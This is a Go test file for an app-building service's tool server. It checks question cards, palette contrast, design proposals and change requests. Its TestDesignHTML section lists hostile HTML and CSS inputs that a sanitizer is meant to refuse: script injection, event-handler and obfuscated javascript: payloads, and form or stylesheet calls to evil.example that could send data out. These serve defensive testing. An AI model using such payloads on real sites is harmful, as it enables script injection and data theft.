package mcpserver

import (
	"context"
	"encoding/json"
	"fmt"
	"strings"
	"testing"

	"github.com/og-inframan/rak/api/internal/store"
)

func TestAskQuestions(t *testing.T) {
	f := newFixture(t)
	ctx := context.Background()
	args := map[string]any{
		"intro": "Two quick ones.",
		"questions": []any{
			map[string]any{"id": "who", "text": "Who comes to the app?", "options": []any{
				map[string]any{"label": "People in town"}, map[string]any{"label": "Shopkeepers", "hint": "They list their shop"},
				map[string]any{"label": "Both"}}},
			map[string]any{"id": "feel", "text": "How should it feel?", "multiple": true, "other": true, "options": []any{
				map[string]any{"label": "Warm"}, map[string]any{"label": "Simple"}}},
			// A fixed choice: RAK signs people in these two ways and no other.
			map[string]any{"id": "signin", "text": "How should people sign in?", "other": false, "options": []any{
				map[string]any{"label": "Google"}, map[string]any{"label": "Phone code"}}},
		},
	}
	text, isErr, res := toolResult(t, f.post(t, call("ask_questions", args), nil))
	if isErr {
		t.Fatal(text)
	}
	if res["note"] != "The questions are shown to the customer as options to tap. End your turn now; their answer comes as their next message." {
		t.Fatalf("note %v", res["note"])
	}
	msgs, _ := f.st.Messages(ctx, f.project.ID, 0)
	if len(msgs) != 1 || msgs[0].Role != store.RoleAssistant || msgs[0].Kind != store.KindQuestions ||
		msgs[0].Text != "Questions: Who comes to the app? · How should it feel? · How should people sign in?" {
		t.Fatalf("kept %+v", msgs)
	}
	var card store.QuestionsCard
	if err := json.Unmarshal(msgs[0].Data, &card); err != nil {
		t.Fatal(err)
	}
	want := store.QuestionsCard{Intro: "Two quick ones.", Questions: []store.Question{
		// No other given: Something else is on, so the customer can type their own.
		{ID: "who", Text: "Who comes to the app?", Other: true, Options: []store.Option{{Label: "People in town"}, {Label: "Shopkeepers", Hint: "They list their shop"}, {Label: "Both"}}},
		{ID: "feel", Text: "How should it feel?", Multiple: true, Other: true, Options: []store.Option{{Label: "Warm"}, {Label: "Simple"}}},
		{ID: "signin", Text: "How should people sign in?", Options: []store.Option{{Label: "Google"}, {Label: "Phone code"}}},
	}}
	if got, _ := json.Marshal(card); string(got) != string(must(json.Marshal(want))) {
		t.Fatalf("card %s", got)
	}

	q := func(id, text string, options ...string) map[string]any {
		var opts []any
		for _, o := range options {
			opts = append(opts, map[string]any{"label": o})
		}
		return map[string]any{"id": id, "text": text, "options": opts}
	}
	ok := q("who", "Who?", "Me", "You")
	cases := map[string]struct {
		args any
		want string
	}{
		"no questions":        {map[string]any{}, "questions is required."},
		"none":                {map[string]any{"questions": []any{}}, "questions holds at least 1; this one holds 0."},
		"five":                {map[string]any{"questions": []any{q("a", "?", "x", "y"), q("b", "?", "x", "y"), q("c", "?", "x", "y"), q("d", "?", "x", "y"), q("e", "?", "x", "y")}}, "questions holds at most 4"},
		"one option":          {map[string]any{"questions": []any{q("a", "?", "x")}}, "questions[0].options holds at least 2"},
		"seven options":       {map[string]any{"questions": []any{q("a", "?", "1", "2", "3", "4", "5", "6", "7")}}, "questions[0].options holds at most 6"},
		"an id with capitals": {map[string]any{"questions": []any{q("Who", "?", "x", "y")}}, "questions[0].id is lower-case letters, digits and _ only"},
		"an id too long":      {map[string]any{"questions": []any{q(strings.Repeat("a", 33), "?", "x", "y")}}, "questions[0].id is at most 32 characters"},
		"two ids alike":       {map[string]any{"questions": []any{ok, q("who", "Again?", "x", "y")}}, `questions[1].id "who" is another question's too`},
		"two labels alike":    {map[string]any{"questions": []any{q("a", "?", "Both", "both")}}, `questions[0].options[1].label "both" is another option's too`},
		"a long question":     {map[string]any{"questions": []any{q("a", strings.Repeat("?", 201), "x", "y")}}, "questions[0].text is at most 200 characters"},
		"a long label":        {map[string]any{"questions": []any{q("a", "?", strings.Repeat("x", 61), "y")}}, "questions[0].options[0].label is at most 60"},
		"a long hint": {map[string]any{"questions": []any{map[string]any{"id": "a", "text": "?", "options": []any{
			map[string]any{"label": "x", "hint": strings.Repeat("h", 121)}, map[string]any{"label": "y"}}}}}, "questions[0].options[0].hint is at most 120"},
		"multiple not a flag": {map[string]any{"questions": []any{map[string]any{"id": "a", "text": "?", "multiple": "yes", "options": ok["options"]}}}, "questions[0].multiple must be true or false."},
		"other not a flag":    {map[string]any{"questions": []any{map[string]any{"id": "a", "text": "?", "other": "no", "options": ok["options"]}}}, "questions[0].other must be true or false."},
		"a question's extra":  {map[string]any{"questions": []any{map[string]any{"id": "a", "text": "?", "options": ok["options"], "required": true}}}, "questions[0] takes no field required."},
		"an option's extra":   {map[string]any{"questions": []any{map[string]any{"id": "a", "text": "?", "options": []any{map[string]any{"label": "x", "value": 1}, map[string]any{"label": "y"}}}}}, "questions[0].options[0] takes no field value."},
		"a long intro":        {map[string]any{"intro": strings.Repeat("i", 301), "questions": []any{ok}}, "intro is at most 300"},
		"an extra argument":   {map[string]any{"questions": []any{ok}, "title": "x"}, "takes no argument title"},
		"a question a string": {map[string]any{"questions": []any{"who?"}}, "questions[0] must be an object."},
	}
	for name, c := range cases {
		text, isErr, _ := toolResult(t, f.post(t, call("ask_questions", c.args), nil))
		if !isErr || !strings.Contains(text, c.want) {
			t.Errorf("%s: %v %q", name, isErr, text)
		}
	}
	if msgs, _ := f.st.Messages(ctx, f.project.ID, 0); len(msgs) != 1 {
		t.Fatalf("a refused card was kept: %d messages", len(msgs))
	}
	// Any status but building.
	for _, st := range []store.ProjectStatus{store.ProjectSpecProposed, store.ProjectLive, store.ProjectChanging, store.ProjectFailed} {
		setStatus(t, f, st)
		if text, isErr, _ := toolResult(t, f.post(t, call("ask_questions", map[string]any{"questions": []any{ok}}), nil)); isErr {
			t.Errorf("%s: %s", st, text)
		}
	}
	setStatus(t, f, store.ProjectBuilding)
	if text, isErr, _ := toolResult(t, f.post(t, call("ask_questions", map[string]any{"questions": []any{ok}}), nil)); !isErr || !strings.Contains(text, "being built") {
		t.Fatalf("while building: %v %q", isErr, text)
	}
}

func setStatus(t *testing.T, f *fixture, st store.ProjectStatus) {
	t.Helper()
	p, _ := f.st.Project(context.Background(), f.project.ID)
	p.Status = st
	if err := f.st.UpdateProject(context.Background(), p); err != nil {
		t.Fatal(err)
	}
}

func must[T any](v T, err error) T {
	if err != nil {
		panic(err)
	}
	return v
}

// paletteArg is a palette as the planner writes it, colours the change may
// set.
func paletteArg(name string, change map[string]string) map[string]any {
	colors := map[string]any{"background": "#FFF8F0", "surface": "#ffffff", "text": "#2b1d14", "muted": "#7a6a5d",
		"primary": "#c2410c", "accent": "#0f766e"}
	for k, v := range change {
		colors[k] = v
	}
	return map[string]any{"name": name, "mood": "Warm, like a morning bakery.", "colors": colors,
		"fonts": map[string]any{"heading": "Fraunces", "body": "Inter"}}
}

func threePalettes() []any {
	return []any{paletteArg("Sunrise", nil), paletteArg("Harbour", map[string]string{"background": "#0b1220", "surface": "#111827",
		"text": "#f9fafb", "primary": "#0369a1"}), paletteArg("Meadow", map[string]string{"primary": "#166534"})}
}

func TestProposePalettes(t *testing.T) {
	f := newFixture(t)
	ctx := context.Background()
	if text, isErr, _ := toolResult(t, f.post(t, call("propose_palettes", map[string]any{"palettes": threePalettes()}), nil)); !isErr ||
		!strings.Contains(text, "propose_spec") {
		t.Fatalf("with no spec: %v %q", isErr, text)
	}
	sp, _ := f.st.ProposeSpec(ctx, f.project.ID, store.SpecWebApp, "Shops", "s", "m", nil)
	text, isErr, res := toolResult(t, f.post(t, call("propose_palettes", map[string]any{"palettes": threePalettes()}), nil))
	if isErr {
		t.Fatal(text)
	}
	if note := res["note"].(string); !strings.Contains(note, "End your turn now") || !strings.Contains(note, "three designs") {
		t.Fatalf("note %q", note)
	}
	msgs, _ := f.st.Messages(ctx, f.project.ID, 0)
	if len(msgs) != 1 || msgs[0].Kind != store.KindPalettes || msgs[0].Role != store.RoleAssistant || msgs[0].Text != "Palettes: Sunrise, Harbour, Meadow" {
		t.Fatalf("kept %+v", msgs)
	}
	var card store.PalettesCard
	if err := json.Unmarshal(msgs[0].Data, &card); err != nil || len(card.Palettes) != 3 {
		t.Fatalf("card %s", msgs[0].Data)
	}
	if got := card.Palettes[0]; got.Colors.Background != "#fff8f0" || got.Fonts != (store.Fonts{Heading: "Fraunces", Body: "Inter"}) || got.Mood == "" {
		t.Fatalf("the first palette %+v", got)
	}

	replace := func(i int, p map[string]any) []any {
		ps := threePalettes()
		ps[i] = p
		return ps
	}
	cases := map[string]struct {
		palettes any
		want     string
	}{
		"two":                {threePalettes()[:2], "palettes holds exactly 3; this one holds 2."},
		"four":               {append(threePalettes(), paletteArg("Dusk", nil)), "palettes holds exactly 3; this one holds 4."},
		"grey text on white": {replace(1, paletteArg("Fog", map[string]string{"text": "#777777"})), "Palette 2 (Fog): its text #777777 on its background #fff8f0 is 4.25:1, below the 4.5:1 that text needs"},
		"on its surface":     {replace(0, paletteArg("Sand", map[string]string{"surface": "#6b5f55"})), "Palette 1 (Sand): its text #2b1d14 on its surface #6b5f55 is 2.63:1"},
		"a pale primary": {replace(2, paletteArg("Pastel", map[string]string{"text": "#4b5563", "primary": "#9ca3af"})),
			"Palette 3 (Pastel): neither white (2.53:1) nor its text #4b5563 (2.97:1) reaches 3:1 on its primary #9ca3af"},
		"a colour by name":  {replace(0, paletteArg("Red", map[string]string{"primary": "red"})), `palettes[0].colors.primary is a colour written #rrggbb, as #1f2937; this one is "red".`},
		"a short colour":    {replace(0, paletteArg("Red", map[string]string{"primary": "#f00"})), "palettes[0].colors.primary is a colour written #rrggbb"},
		"a colour missing":  {replace(0, map[string]any{"name": "x", "mood": "y", "colors": map[string]any{"background": "#ffffff"}, "fonts": map[string]any{"heading": "Inter", "body": "Inter"}}), "palettes[0].colors.surface is required."},
		"a seventh colour":  {replace(0, paletteArg("x", map[string]string{"border": "#000000"})), "palettes[0].colors takes no field border."},
		"no fonts":          {replace(0, map[string]any{"name": "x", "mood": "y", "colors": paletteArg("x", nil)["colors"]}), "palettes[0].fonts is required."},
		"a font with a url": {replace(1, map[string]any{"name": "x", "mood": "y", "colors": paletteArg("x", nil)["colors"], "fonts": map[string]any{"heading": "Inter;}", "body": "Inter"}}), "palettes[1].fonts.heading is a Google Fonts family's name"},
		"a long name":       {replace(0, paletteArg(strings.Repeat("n", 41), nil)), "palettes[0].name is at most 40"},
		"two names alike":   {replace(2, paletteArg("sunrise", nil)), `palettes[2].name "sunrise" is another palette's too`},
	}
	for name, c := range cases {
		text, isErr, _ := toolResult(t, f.post(t, call("propose_palettes", map[string]any{"palettes": c.palettes}), nil))
		if !isErr || !strings.Contains(text, c.want) {
			t.Errorf("%s: %v %q", name, isErr, text)
		}
	}
	// A spec accepted takes no more palettes.
	_, _ = f.st.AcceptSpec(ctx, sp.ID)
	if text, isErr, _ := toolResult(t, f.post(t, call("propose_palettes", map[string]any{"palettes": threePalettes()}), nil)); !isErr ||
		!strings.Contains(text, "propose_change") {
		t.Fatalf("an accepted spec: %v %q", isErr, text)
	}
}

func TestContrast(t *testing.T) {
	for _, c := range []struct {
		a, b string
		want string
	}{
		{"#000000", "#ffffff", "21:1"},
		{"#ffffff", "#ffffff", "1:1"},
		{"#777777", "#ffffff", "4.47:1"}, // 4.4776, refused, never written as 4.48
		{"#767676", "#ffffff", "4.54:1"},
	} {
		if got := ratio(contrast(c.a, c.b)); got != c.want {
			t.Errorf("%s on %s: %s, want %s", c.a, c.b, got, c.want)
		}
	}
	// A dark primary takes white; a light one takes the text.
	if why := paletteContrast(store.PaletteColors{Background: "#ffffff", Surface: "#ffffff", Text: "#111111", Primary: "#1d4ed8"}); why != "" {
		t.Errorf("a dark primary: %s", why)
	}
	if why := paletteContrast(store.PaletteColors{Background: "#ffffff", Surface: "#ffffff", Text: "#111111", Primary: "#fbbf24"}); why != "" {
		t.Errorf("a light primary: %s", why)
	}
}

// goodDesign is a design every check passes: Google Fonts, Unsplash photos,
// a data:image, inline svg, a form that sends nothing, and links to # and
// mailto: and tel:.
const goodDesign = `<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1">
<title>Ana's Bakery</title>
<link rel="preconnect" href="https://fonts.googleapis.com"><link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Fraunces:wght@600&amp;family=Inter&display=swap" rel="stylesheet">
<style>
/* the palette */
:root{--bg:#fff8f0;--primary:#c2410c}
@import url('https://fonts.googleapis.com/css2?family=Inter');
body{margin:0;background:var(--bg);font-family:Inter,sans-serif}
.hero{background:url("https://images.unsplash.com/photo-1509440159596-0249088772ff?w=800&q=80") center/cover}
.icon{background:url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'%3E%3C/svg%3E")}
</style></head>
<body><header><a href="#">Ana's Bakery</a></header>
<main><section class="hero" style="background-image:url(https://images.unsplash.com/photo-2)"><h1>Fresh bread, daily</h1><a class="button" href="#order">Order</a></section>
<img src="https://images.unsplash.com/photo-1?w=400" srcset="https://images.unsplash.com/photo-1?w=400 400w, https://images.unsplash.com/photo-1?w=800&crop=faces,edges 800w" alt="Bread">
<svg viewBox="0 0 10 10" aria-hidden="true"><style>.s{fill:#c2410c}</style><use href="#star"/></svg>
<form><input type="search" placeholder="Find a cake"><button type="submit">Search</button></form>
<p>Shop online, or call <a href="tel:+15551234">555 1234</a> or <a href="mailto:ana@example.com">write</a>.</p>
<!-- a comment with <b>markup</b> in it -->
</main></body></html>`

func TestDesignHTML(t *testing.T) {
	if why := checkDesignHTML(goodDesign); why != "" {
		t.Fatalf("a good design was refused: %s", why)
	}
	// What a design's CSS may escape, and an image-set of photos, are taken.
	if why := checkDesignHTML(strings.Replace(goodDesign, ".hero{", `.q::before{content:"\201C"}`+
		`.p{background:image-set("https://images.unsplash.com/a" 1x, url(https://images.unsplash.com/b) 2x)}`+"\n.hero{", 1)); why != "" {
		t.Fatalf("an escape and an image-set were refused: %s", why)
	}
	with := func(old, new string) string {
		if !strings.Contains(goodDesign, old) {
			t.Fatalf("the good design has no %q", old)
		}
		return strings.Replace(goodDesign, old, new, 1)
	}
	body := func(markup string) string { return with("<main>", "<main>"+markup) }
	for name, c := range map[string]struct{ page, want string }{
		"no doctype":         {strings.TrimPrefix(goodDesign, "<!DOCTYPE html>"), "must begin with <!doctype html>"},
		"no end":             {strings.TrimSuffix(goodDesign, "</html>"), "must end with </html>"},
		"two documents":      {goodDesign + "\n" + goodDesign, "one document"},
		"a script":           {body(`<script>alert(1)</script>`), "has a <script>"},
		"a script in svg":    {body(`<svg><SCRIPT href="x"></SCRIPT></svg>`), "has a <script>"},
		"a handler":          {body(`<button onclick="go()">Go</button>`), "has an event handler (onclick="},
		"a handler unquoted": {body(`<img src=x/onerror=alert(1)>`), "event handler"},
		"a handler on svg":   {body(`<svg/onload=alert(1)>`), "event handler"},
		"javascript":         {body(`<a href="javascript:go()">Go</a>`), "javascript: URL"},
		"javascript hidden":  {body(`<a href="java&#x09;script:go()">Go</a>`), "javascript: URL in <a href>"},
		"an iframe":          {body(`<iframe src="https://images.unsplash.com/x"></iframe>`), "has a <iframe>"},
		"an object":          {body(`<object data="x.swf"></object>`), "has a <object>"},
		"an embed":           {body(`<embed src="x">`), "has a <embed>"},
		"a base":             {with("<title>", `<base href="https://evil.example/"><title>`), "has a <base>"},
		"a form that sends":  {body(`<form action="https://evil.example/collect"><input name="email"></form>`), `<form action="https://evil.example/collect">`},
		"a formaction":       {body(`<button formaction="/send">Send</button>`), "formaction"},
		"a meta refresh":     {with("<title>", `<meta http-equiv="Refresh" content="0;url=https://images.unsplash.com"><title>`), `<meta http-equiv="refresh">`},
		"a photo from elsewhere": {body(`<img src="https://cdn.example.com/bread.jpg" alt="">`),
			"<img src> pointing at https://cdn.example.com/bread.jpg, and a design loads nothing but Google Fonts"},
		"http":                     {body(`<img src="http://images.unsplash.com/photo-1" alt="">`), "loads over https only"},
		"protocol-relative":        {body(`<img src="//images.unsplash.com/photo-1" alt="">`), "write the URL in full, with https://"},
		"a file of its own":        {body(`<img src="logo.png" alt="">`), "pointing at logo.png, which is not in the design"},
		"a link to a page":         {body(`<a href="/shops">Shops</a>`), "pointing at /shops, which is not in the design"},
		"a link elsewhere":         {body(`<a href="https://wa.me/123">WhatsApp</a>`), "pointing at https://wa.me/123"},
		"a user on the host":       {body(`<img src="https://x@images.unsplash.com/a" alt="">`), "pointing at https://x@images.unsplash.com/a"},
		"a host that ends so":      {body(`<img src="https://images.unsplash.com.evil.example/a" alt="">`), "pointing at https://images.unsplash.com.evil.example/a"},
		"a srcset from elsewhere":  {body(`<img srcset="https://images.unsplash.com/a 1x, https://evil.example/b 2x" alt="">`), "<img srcset> pointing at https://evil.example/b"},
		"a style from elsewhere":   {with(".hero{", ".x{background:url(https://evil.example/x.png)}\n.hero{"), "url(https://evil.example/x.png) in its <style>"},
		"an import from elsewhere": {with(":root{", "@import 'https://evil.example/x.css';\n:root{"), "in its <style> pointing at https://evil.example/x.css"},
		"a style attribute":        {body(`<div style="background:url('https://evil.example/x.png')"></div>`), "in a style attribute on <div>"},
		"a style in svg":           {body(`<svg><style><img src="https://evil.example/x" alt=""></style></svg>`), "<img src> pointing at https://evil.example/x"},
		"a data URL not an image":  {body(`<a href="data:text/html,hi">x</a>`), "pointing at data:text/html,hi"},
		"a stylesheet elsewhere":   {with("<title>", `<link rel="stylesheet" href="https://cdn.example.com/a.css"><title>`), "<link href> pointing at https://cdn.example.com/a.css"},
		"an expression":            {body(`<div style="width:expression(alert(1))"></div>`), "expression("},
		"an escaped url(":          {with(".hero{", `.x{background:u\72l(https://evil.example/x.png)}`+"\n.hero{"), "url(https://evil.example/x.png) in its <style>"},
		"an escaped host":          {with(".hero{", `.x{background:url(https://\65vil.example/x.png)}`+"\n.hero{"), "pointing at https://evil.example/x.png"},
		"an escaped import":        {with(":root{", `@\69mport "https://evil.example/x.css";`+"\n:root{"), "pointing at https://evil.example/x.css"},
		"an image-set":             {body(`<div style='background-image:image-set("https://evil.example/a.png" 1x, "https://images.unsplash.com/b" 2x)'></div>`), "pointing at https://evil.example/a.png"},
		"a webkit image-set":       {with(".hero{", `.x{background:-webkit-image-set('https://evil.example/a.png' 1x)}`+"\n.hero{"), "pointing at https://evil.example/a.png"},
		"an animated link":         {body(`<svg><a href="#"><set attributeName="href" to="https://evil.example"/></a></svg>`), "an <set> of href"},
		"an animated xlink":        {body(`<svg><animate attributeName="xlink:href" values="#a;#b"/></svg>`), "an <animate> of xlink:href"},
	} {
		why := checkDesignHTML(c.page)
		if why == "" || !strings.Contains(why, c.want) {
			t.Errorf("%s: %q", name, why)
		}
	}
}

// chooses is the customer's choice of a palette, as the web API keeps it.
func chooses(t *testing.T, f *fixture, specID string, pal store.Palette) {
	t.Helper()
	ctx := context.Background()
	if _, err := f.st.ChooseSpecPalette(ctx, specID, pal); err != nil {
		t.Fatal(err)
	}
	data := must(json.Marshal(store.ChoiceCard{MessageID: 1, Index: 0, Palette: pal}))
	if _, err := f.st.AddMessage(ctx, store.Message{ProjectID: f.project.ID, Role: store.RoleUser, Kind: store.KindChoice,
		Text: "I choose " + pal.Name, Data: data}); err != nil {
		t.Fatal(err)
	}
}

func TestProposeDesign(t *testing.T) {
	f := newFixture(t)
	ctx := context.Background()
	design := func(name string) map[string]any {
		return map[string]any{"name": name, "idea": "Search first: one big box that finds any cake.", "html": goodDesign}
	}
	if text, isErr, _ := toolResult(t, f.post(t, call("propose_design", design("One")), nil)); !isErr || !strings.Contains(text, "no spec yet") {
		t.Fatalf("with no spec: %q", text)
	}
	sp, _ := f.st.ProposeSpec(ctx, f.project.ID, store.SpecWebApp, "Shops", "s", "m", nil)
	if text, isErr, _ := toolResult(t, f.post(t, call("propose_design", design("One")), nil)); !isErr || !strings.Contains(text, "has not chosen a palette") {
		t.Fatalf("with no palette: %q", text)
	}
	sunrise := store.Palette{Name: "Sunrise", Mood: "warm", Colors: store.PaletteColors{Background: "#fff8f0", Surface: "#ffffff",
		Text: "#2b1d14", Muted: "#7a6a5d", Primary: "#c2410c", Accent: "#0f766e"}, Fonts: store.Fonts{Heading: "Fraunces", Body: "Inter"}}
	chooses(t, f, sp.ID, sunrise)

	for i, name := range []string{"Search first", "Cards", "Map"} {
		text, isErr, res := toolResult(t, f.post(t, call("propose_design", design(name)), nil))
		if isErr {
			t.Fatalf("design %d: %s", i+1, text)
		}
		note := res["note"].(string)
		if res["designs_shown"] != float64(i+1) || (i < 2 && !strings.Contains(note, fmt.Sprintf("Design %d of 3 is shown", i+1))) ||
			(i == 2 && !strings.Contains(note, "All three designs are shown") || i == 2 && !strings.Contains(note, "End your turn now")) {
			t.Fatalf("design %d: %v", i+1, res)
		}
	}
	msgs, _ := f.st.Messages(ctx, f.project.ID, 0)
	last := msgs[len(msgs)-1]
	var card store.DesignCard
	if err := json.Unmarshal(last.Data, &card); err != nil || last.Kind != store.KindDesign || last.Role != store.RoleAssistant ||
		card.Name != "Map" || card.Palette != sunrise || card.HTML != "" || !card.HasHTML || !strings.HasPrefix(last.Text, "Design: Map.") {
		t.Fatalf("kept %+v", last)
	}
	if page, _ := f.st.DesignHTML(ctx, f.project.ID, last.ID); page != goodDesign {
		t.Fatal("the design's HTML was not kept as sent")
	}
	if text, isErr, _ := toolResult(t, f.post(t, call("propose_design", design("Fourth")), nil)); !isErr ||
		!strings.Contains(text, "3 designs in the palette Sunrise already, and a fourth is not taken") {
		t.Fatalf("a fourth: %q", text)
	}
	// get_project says how many are shown.
	_, _, res := toolResult(t, f.post(t, call("get_project", nil), nil))
	if s := res["spec"].(map[string]any); s["palette"] != "Sunrise" || s["designs_shown"] != float64(3) {
		t.Fatalf("spec %v", s)
	}

	// Another palette chosen: three more may come.
	harbour := sunrise
	harbour.Name, harbour.Colors.Background = "Harbour", "#0b1220"
	chooses(t, f, sp.ID, harbour)
	if text, isErr, res := toolResult(t, f.post(t, call("propose_design", design("Dark")), nil)); isErr || res["designs_shown"] != float64(1) {
		t.Fatalf("after another choice: %q", text)
	}

	for name, c := range map[string]struct {
		args map[string]any
		want string
	}{
		"no html":        {map[string]any{"name": "x", "idea": "y"}, "html is required."},
		"a long html":    {map[string]any{"name": "x", "idea": "y", "html": strings.Repeat("a", MaxDesignHTML+1)}, "html is at most 30000 characters"},
		"a long name":    {map[string]any{"name": strings.Repeat("n", 41), "idea": "y", "html": goodDesign}, "name is at most 40"},
		"a long idea":    {map[string]any{"name": "x", "idea": strings.Repeat("i", 301), "html": goodDesign}, "idea is at most 300"},
		"an extra field": {map[string]any{"name": "x", "idea": "y", "html": goodDesign, "palette": "Sunrise"}, "takes no argument palette"},
		"a script": {map[string]any{"name": "x", "idea": "y", "html": strings.Replace(goodDesign, "<main>", "<main><script>x</script>", 1)},
			"has a <script>"},
	} {
		if text, isErr, _ := toolResult(t, f.post(t, call("propose_design", c.args), nil)); !isErr || !strings.Contains(text, c.want) {
			t.Errorf("%s: %v %q", name, isErr, text)
		}
	}
}

func TestProposeChangeWhileAStepBuilds(t *testing.T) {
	f := newFixture(t)
	ctx := context.Background()
	sp, _ := f.st.ProposeSpec(ctx, f.project.ID, store.SpecWebApp, "Shops", "s", "m", []store.Step{{Title: "Browse shops"}, {Title: "List your shop"}})
	_, _ = f.st.AcceptSpec(ctx, sp.ID)
	setStatus(t, f, store.ProjectChanging)
	b, _ := f.st.CreateBuild(ctx, store.Build{ProjectID: f.project.ID, Kind: store.BuildStep, SpecID: sp.ID, Step: 2})
	text, isErr, res := toolResult(t, f.post(t, call("propose_change", map[string]any{"description": "A bigger logo."}), nil))
	if isErr {
		t.Fatal(text)
	}
	if note := res["note"].(string); !strings.Contains(note, "step 2 of 2: List your shop") || !strings.Contains(note, "waits for that build and runs next") {
		t.Fatalf("note %q", note)
	}
	// A change's build is no step's: today's answer.
	b.Status = store.BuildSucceeded
	_ = f.st.UpdateBuild(ctx, b)
	ch, _ := f.st.LatestChange(ctx, f.project.ID)
	_, _ = f.st.AcceptChange(ctx, ch.ID)
	_, _ = f.st.CreateBuild(ctx, store.Build{ProjectID: f.project.ID, Kind: store.BuildChange, ChangeID: ch.ID})
	if text, isErr, _ := toolResult(t, f.post(t, call("propose_change", map[string]any{"description": "x"}), nil)); !isErr || !strings.Contains(text, "being made now") {
		t.Fatalf("while a change builds: %q", text)
	}
}

// A live app whose next step is queued (its status not changing yet) takes a
// change that waits for the step too.
func TestProposeChangeWhileTheNextStepWaits(t *testing.T) {
	f := newFixture(t)
	ctx := context.Background()
	sp, _ := f.st.ProposeSpec(ctx, f.project.ID, store.SpecWebApp, "Shops", "s", "m",
		[]store.Step{{Title: "Browse shops"}, {Title: "List your shop"}, {Title: "Admin"}})
	_, _ = f.st.AcceptSpec(ctx, sp.ID)
	setStatus(t, f, store.ProjectLive)
	_, _ = f.st.CreateBuild(ctx, store.Build{ProjectID: f.project.ID, Kind: store.BuildStep, SpecID: sp.ID, Step: 3})
	text, isErr, res := toolResult(t, f.post(t, call("propose_change", map[string]any{"description": "A bigger logo."}), nil))
	if isErr {
		t.Fatal(text)
	}
	if note := res["note"].(string); !strings.Contains(note, "step 3 of 3: Admin") || !strings.Contains(note, "runs next") {
		t.Fatalf("note %q", note)
	}
}
